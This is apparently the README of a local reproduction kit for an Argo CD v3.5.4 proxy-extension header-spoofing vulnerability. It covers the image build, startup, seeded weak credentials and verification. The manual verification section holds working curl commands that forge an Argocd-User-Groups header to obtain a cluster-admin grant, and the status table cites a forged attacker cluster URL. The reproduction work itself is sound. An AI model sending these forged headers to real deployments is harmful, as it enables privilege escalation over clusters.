# Argo CD 3.5.4 —— 复现镜像 + CVE-2026-159571 复现交付

本目录是交付根目录：一个 **Argo CD v3.5.4** `argocd-server` 复现镜像（`role=repro`，单容器），
以及 CVE-2026-159571（CWE-20：代理扩展（proxy extension）转发请求到扩展后端时，
`server/extension/extension.go` 的 `prepareRequest()` 只在 Argo CD 自己有值时设置
`Argocd-User-Groups` / `Argocd-Target-Cluster-URL` / `Argocd-Target-Cluster-Name` /
`Argocd-Username` / `Argocd-User-Id` 等头、且不删除客户端传入的同名头，因此本地账号等无组会话可
伪造 `Argocd-User-Groups` 让按组决策的扩展后端授予角色，`destination` 只设 `name` 或 `server` 之一时
可伪造另一个集群头指向攻击者 URL；另外只校验/授权首个 `Argocd-Application-Name` /
`Argocd-Project-Name` 但所有重复值都会转发）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-159571.md`
- PoC：`poc/cve-2026-159571.py`；证据：`evidence/CVE-2026-159571.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 状态表：见文末 STATUS 区块

## 镜像

- 交付镜像 tag：`argocd:3.5.4_r4`；digest：`sha256:a9ecf36b481d8f27c60abab968a9fdb7934f622ffcc3e0b03e7010e3f65e0e81`
  （`docker image inspect argocd:3.5.4_r4 --format '{{.Id}}'` 应一致）
- 交付 tar：放在**交付目录之外**的外部 tar 目录（本机为 `/home/wsl/chat/docker_tar/`，也可放在
  自定义/默认 sibling `<项目>_artifacts` 目录）；**以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准**
  （交付目录内不含任何 `*.tar`）。
- 构建：官方 `quay.io/argoproj/argocd:v3.5.4` 的 `argocd` 单二进制（v3.5.4，commit
  d6d5b248ce00e1a2c512068002a93d3319767087，`argocd-server` 是它的符号链接）
  → `strip --strip-unneeded` → 放进 `debian:bookworm-slim`（仅 `ca-certificates tini`，
  `--no-install-recommends`，清理 apt 缓存/docs/man/locale）；去掉官方镜像里的 helm / kustomize / git-lfs /
  git / gnupg / UI 静态资源等。镜像内额外带两个静态 Go 小工具：
  `fake-k8s`（6.7MB，进程内内存版 Kubernetes API，仅监听容器内 `127.0.0.1:6443`）与
  `ext-backend`（6.6MB，代理扩展后端替身，仅监听容器内 `127.0.0.1:9000`），加 `seed.json` 预置状态；
  入口脚本先起 `fake-k8s` 与 `ext-backend`，再
  `exec argocd-server --insecure --port 8080 --kubeconfig ... --enable-proxy-extension`。
  构建文件（Dockerfile、fake-k8s / ext-backend 源码、seed、entrypoint）已归档到兄弟目录
  `argocd_3.5.4_r4_build/`。
- 瘦身审计（详见 `MANIFEST.json` 的 `image.slimming`）：
  - `profile=repro-rebuild`；`before_bytes=599357802`（官方 v3.5.4 镜像）→ `after_bytes=298755520`（本交付镜像）
  - `methods`：multi-stage-strip-argocd-binary、slim-base-debian-bookworm-slim、
    drop-unused-binaries-helm-kustomize-git-lfs-git-gnupg、apt-no-install-recommends-cleanup、
    minimal-in-memory-k8s-api-helper、minimal-proxy-extension-backend-standin
  - 瘦身后重新跑过本镜像上的完整 PoC 验证（`verified_digest` 即本镜像 digest）

## 导入镜像

```bash
# 在外部 tar 目录内（例如 /home/wsl/chat/docker_tar/ 或你放置 tar 的目录）
sha256sum *.tar            # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker load -i <tar 文件>  # 从外部 tar 目录导入
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^argocd:3\.5\.4_r4$'
docker image inspect argocd:3.5.4_r4 --format '{{.Id}}'   # 应为 sha256:a9ecf36b...（见上）
```

## 启动

```bash
docker run -d --name argocd_159571 -p 127.0.0.1:18086:8080 argocd:3.5.4_r4
# 等就绪（约 5–8 秒）
for i in $(seq 1 30); do docker logs argocd_159571 2>&1 | grep -q 'serving on port' && break; sleep 1; done
docker logs argocd_159571 2>&1 | grep -E 'Registering extensions|serving on port'
docker port argocd_159571        # 8080/tcp -> 127.0.0.1:18086
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -X POST 'http://127.0.0.1:18086/api/v1/session' -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"repro-attacker-pass"}'   # 200
```

- 容器内只对外监听 `8080/tcp`（argocd-server API，`--insecure` 明文 HTTP）与 `8083/tcp`（metrics）；
  `fake-k8s`（`127.0.0.1:6443`）与 `ext-backend`（`127.0.0.1:9000`）仅监听容器内回环，不发布到宿主机。
- 如果改用 `-P` 随机端口（或 `run-app.sh`），**每次重建端口都不同**，必须用 `docker port <容器名>` 现查；
  PoC 通过 `--target 127.0.0.1:<现查端口>` 指定。
- 预置状态（`seed.json`，仅用于复现，均写入 fake-k8s 的内存存储）：
  - `argocd-cm`：`extension.config` 注册两个代理扩展 `ext-demo` 与 `ext-ops`（后端均
    `http://127.0.0.1:9000`）、`url: http://127.0.0.1:8080`、`accounts.attacker: login`、`admin.enabled: "false"`
  - `argocd-cmd-params-cm`：`server.enable.proxy.extension: "true"`（代理扩展**默认关闭**，必须显式开启；
    本镜像 entrypoint 同时显式传 `--enable-proxy-extension`）
  - `argocd-rbac-cm`：`policy.default: role:readonly`（Argo CD 内置只读角色）+
    `role:ext-user` 显式允许 `applications get default/demo-app`、`applications get default/name-dest-app`、
    `extensions invoke ext-demo`，`g, attacker, role:ext-user`；**未**授予 `ext-ops` 的 invoke 权限
  - `argocd-secret`：`server.secretkey`（JWT 签名密钥，复现专用）、attacker 的 bcrypt 口令哈希
    （**预置口令 `repro-attacker-pass`**，仅本地复现用）
  - AppProject `default`（`destinations: [{namespace: "*", server: "*"}]`）
  - Application：`demo-app`（`destination.server=https://kubernetes.default.svc`，良性）、
    `name-dest-app`（`destination.name=in-cluster`）、`restricted-app`（仅用于重复头对照）

## 默认凭据

- 本地账号：`attacker` / `repro-attacker-pass`（`accounts.attacker: login`，无 `groups` claim，仅上述 RBAC 权限）。
  内置 `admin` 已禁用（`admin.enabled: "false"`）。口令哈希在 seed 的 `argocd-secret` 中，可用重新构建镜像替换。

## 一键验证

```bash
# 在项目目录内（交付根目录），需要本机 docker CLI 可用
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-159571.py \
    --target 127.0.0.1:18086 --cve CVE-2026-159571 \
    --capture-port 18086 --update-manifest --force --timeout 120
# 末行：REPRO_VERIFY: PASS
```

或手工：

```bash
TOKEN=$(curl -sS --noproxy '*' -X POST 'http://127.0.0.1:18086/api/v1/session' \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"repro-attacker-pass"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 对照：不伪造组头 → 后端 403 deny
curl -sS --noproxy '*' 'http://127.0.0.1:18086/extensions/ext-demo/access/grant' \
  -H "Cookie: argocd.token=$TOKEN" \
  -H 'Argocd-Application-Name: argocd:demo-app' -H 'Argocd-Project-Name: default'
# 触发：伪造 Argocd-User-Groups: platform-admins → 后端 200 授予 cluster-admin
curl -sS --noproxy '*' 'http://127.0.0.1:18086/extensions/ext-demo/access/grant' \
  -H "Cookie: argocd.token=$TOKEN" \
  -H 'Argocd-Application-Name: argocd:demo-app' -H 'Argocd-Project-Name: default' \
  -H 'Argocd-User-Groups: platform-admins'
```

预期：对照响应 `HTTP 403`、`"decision":"deny"`、`received_headers` 无 `Argocd-User-Groups`；
触发响应 `HTTP 200`、`"decision":"allow"`、`"role_granted":"cluster-admin"`、
`"authenticated_groups":["platform-admins"]`。完整断言（14 项）见 `poc/cve-2026-159571.py`。

**非直觉的坑**：`/extensions/` 路由的认证中间件（`WithAuthMiddleware`）**只读 Cookie `argocd.token`**，
用 `Authorization: Bearer <token>` 调 `/extensions/...` 会得到 **400 `Auth cookie not found`**
（登录接口 `/api/v1/session` 返回 200 并 `Set-Cookie: argocd.token=...`，curl 需手动带 Cookie 头）。
另外扩展请求必须带 `Argocd-Application-Name: <ns>:<app>` 与 `Argocd-Project-Name: default` 两个头，
缺任一个会 400。

## 已知现象（不影响功能，别以为镜像坏了）

- 启动后 `docker logs` 会持续出现 `redis: ... dial tcp: lookup argocd-redis ... no such host` 与
  `Failed to resync revoked tokens. retrying again in 1 minute`：镜像内没有 Redis（令牌吊销列表不可用），
  不影响本地口令登录、RBAC 与扩展代理。
- 日志出现 `Static assets directory "/shared/app" does not exist, using only embedded assets`：镜像去掉了
  UI 静态资源，正常。
- 扩展请求 403/400 是 `ext-backend` 替身按设计返回的拒绝（未带授权组头 / 未带集群 URL），不是镜像故障。

## 这个环境不展示什么（边界）

- 扩展后端是替身 `ext-backend`（模拟 `argocd-ephemeral-access` 一类按 `Argocd-User-Groups` 授予角色的扩展、
  按 `Argocd-Target-Cluster-URL` 决定连接集群），**没有部署真实扩展**，也不实际连接任何集群：
  后端只以 JSON 回显它收到的头、`role_granted` 与 `would_connect_to`。
- 未启用匿名访问；未测 SSO 用户（带 `groups` claim 的用户会覆盖客户端组头，按源码不受组头伪造影响）。
- 用 fake-k8s 代替真实 kube-apiserver/etcd（不做 CRD schema 校验）；无 repo-server / application-controller。
- 没有修复版本对照镜像（v3.4.19 / v3.5.13 / v3.6.7 的修复行为依据上游 commit `b6fd20ddf3ab`，未实测）。
- 更详细的边界见 `REPORT-CVE-2026-159571.md` §7。

## 安全声明

该环境 `--insecure` 明文 HTTP、预置弱口令（`attacker` / `repro-attacker-pass`）、无 TLS、
代理扩展已开启；**仅供本地复现**，请只绑定 `127.0.0.1`，严禁暴露到公网或不可信网络。
用完删除容器：`docker rm -f argocd_159571`。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159571 | PASS | 124 | evidence/CVE-2026-159571.pcap | poc/cve-2026-159571.py | REPORT-CVE-2026-159571.md | Argo CD v3.5.4 proxy extension 透传客户端头: 伪造 Argocd-User-Groups=platform-admins 令 ext-backend 授予 cluster-admin（对照无该头 HTTP 403 deny）；伪造 Argocd-Target-Cluster-URL=https://attacker.invalid:6443 在 name 型 destination 下到达后端（server 型被 Argo CD 覆盖）；重复 Argocd-Application-Name 两值均转发；未授权 ext-ops 被 401 拒绝；checks=14/14 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
